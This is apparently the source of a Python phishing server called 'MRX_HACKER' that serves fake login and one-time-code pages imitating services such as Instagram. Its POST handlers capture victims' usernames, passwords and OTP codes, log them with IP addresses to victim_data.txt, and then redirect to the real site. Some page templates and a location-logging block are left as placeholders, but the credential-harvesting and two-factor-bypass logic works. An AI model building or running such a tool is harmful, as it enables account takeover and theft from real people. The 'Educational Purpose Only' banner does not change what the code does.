import http.server
import socketserver
import datetime
import sys
import os
from urllib.parse import parse_qs, urlparse

PORT = 8080
VERSION = "2.5 - With Fake OTP 2026"
TOOL_NAME = "MRX_HACKER"

MODE = os.getenv("TARGET_MODE", "3")

class TrackerHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, format, *args):
        return

    def do_GET(self):
        client_ip = self.client_address[0]
        user_agent = self.headers.get('User-Agent', 'Unknown')
        time_now = datetime.datetime.now().strftime("%H:%M:%S")
        parsed = urlparse(self.path)
        path = parsed.path

        # Main Login Page
        if path == "/":
            # (Keep all your previous MODE 1 to 8 HTML here - same as v2.4)
            # For brevity, I'm showing only the structure. Copy your previous MODE HTML blocks here.

            if MODE == "1":  # Instagram (example - add others similarly)
                html = """[Your Instagram HTML from previous version]"""
            # ... add all other modes (2,4,5,6,7,8,3) exactly as in v2.4

            # Default Verification Mode
            else:
                html = """[Your verification page from previous version]"""

            self.send_response(200)
            self.send_header("Content-type", "text/html")
            self.end_headers()
            self.wfile.write(html.encode('utf-8'))

        # Fake OTP Page (Triggered after login)
        elif path == "/otp":
            html = """
<html><head><title>Verification</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
body {font-family: system-ui; background:#f8f9fa; display:flex; justify-content:center; padding-top:50px;}
.box {background:white; padding:30px; width:340px; border-radius:8px; box-shadow:0 2px 10px rgba(0,0,0,0.1); text-align:center;}
input {width:100%; padding:14px; font-size:18px; text-align:center; letter-spacing:8px; margin:15px 0; border:2px solid #ddd; border-radius:6px;}
button {width:100%; padding:14px; background:#0066ff; color:white; border:none; border-radius:6px; font-weight:bold; cursor:pointer;}
</style>
</head><body>
<div class="box">
<h2>Enter Security Code</h2>
<p>We sent a code to your email/phone. Enter it below.</p>
<form action="/verify_otp" method="post">
<input type="text" name="otp" maxlength="6" placeholder="______" required>
<button type="submit">Verify</button>
</form>
</div></body></html>
"""
            self.send_response(200)
            self.send_header("Content-type", "text/html")
            self.end_headers()
            self.wfile.write(html.encode('utf-8'))

        # Location Logging (same as before)
        elif path.startswith(("/loc", "/log")):
            # ... (keep your previous location + device logging code exactly as in v2.4)
            pass  # Replace with your previous /loc block

    def do_POST(self):
        if self.path == "/login":
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length).decode('utf-8')
            params = parse_qs(post_data)

            user = params.get('user', [''])[0]
            pwd = params.get('pass', [''])[0]
            time_now = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

            print(f"\n\033[1;31m[!] CREDENTIALS CAPTURED\033[0m")
            print(f"\033[1;33m[+] User : {user}\033[0m")
            print(f"\033[1;33m[+] Pass : {pwd}\033[0m")

            with open("victim_data.txt", "a", encoding="utf-8") as f:
                f.write(f"[{time_now}] IP: {self.client_address[0]} | User: {user} | Pass: {pwd} | Mode: {MODE}\n")

            # Redirect to Fake OTP Page
            self.send_response(302)
            self.send_header("Location", "/otp")
            self.end_headers()

        elif self.path == "/verify_otp":
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length).decode('utf-8')
            params = parse_qs(post_data)

            otp = params.get('otp', [''])[0]
            time_now = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

            print(f"\n\033[1;31m[!] OTP CAPTURED - {time_now}\033[0m")
            print(f"\033[1;32m[+] OTP Code : {otp}\033[0m")

            with open("victim_data.txt", "a", encoding="utf-8") as f:
                f.write(f"[{time_now}] IP: {self.client_address[0]} | OTP: {otp} | Mode: {MODE}\n")

            # Show success or fake error then redirect
            html = """
<html><body style="font-family:sans-serif;text-align:center;padding-top:100px;color:green;">
<h2>✓ Verification Successful</h2>
<p>Redirecting to home...</p>
<script>setTimeout(()=>{window.location.href='https://www.instagram.com';},1500);</script>
</body></html>
"""
            self.send_response(200)
            self.send_header("Content-type", "text/html")
            self.end_headers()
            self.wfile.write(html.encode('utf-8'))


if __name__ == "__main__":
    print(f"\033[1;35m[*] {TOOL_NAME} v{VERSION} - Fake OTP Enabled\033[0m")
    print(f"\033[1;36m[*] Educational Purpose Only | GitHub: https://github.com/zxmoon76-sys\033[0m\n")
    try:
        with socketserver.TCPServer(("", PORT), TrackerHandler) as httpd:
            print(f"\033[1;32m[+] Server running on http://127.0.0.1:{PORT}\033[0m")
            httpd.serve_forever()
    except KeyboardInterrupt:
        print(f"\n\n\033[1;32m[#] {TOOL_NAME} Stopped. All data saved in victim_data.txt\033[0m")
        sys.exit()
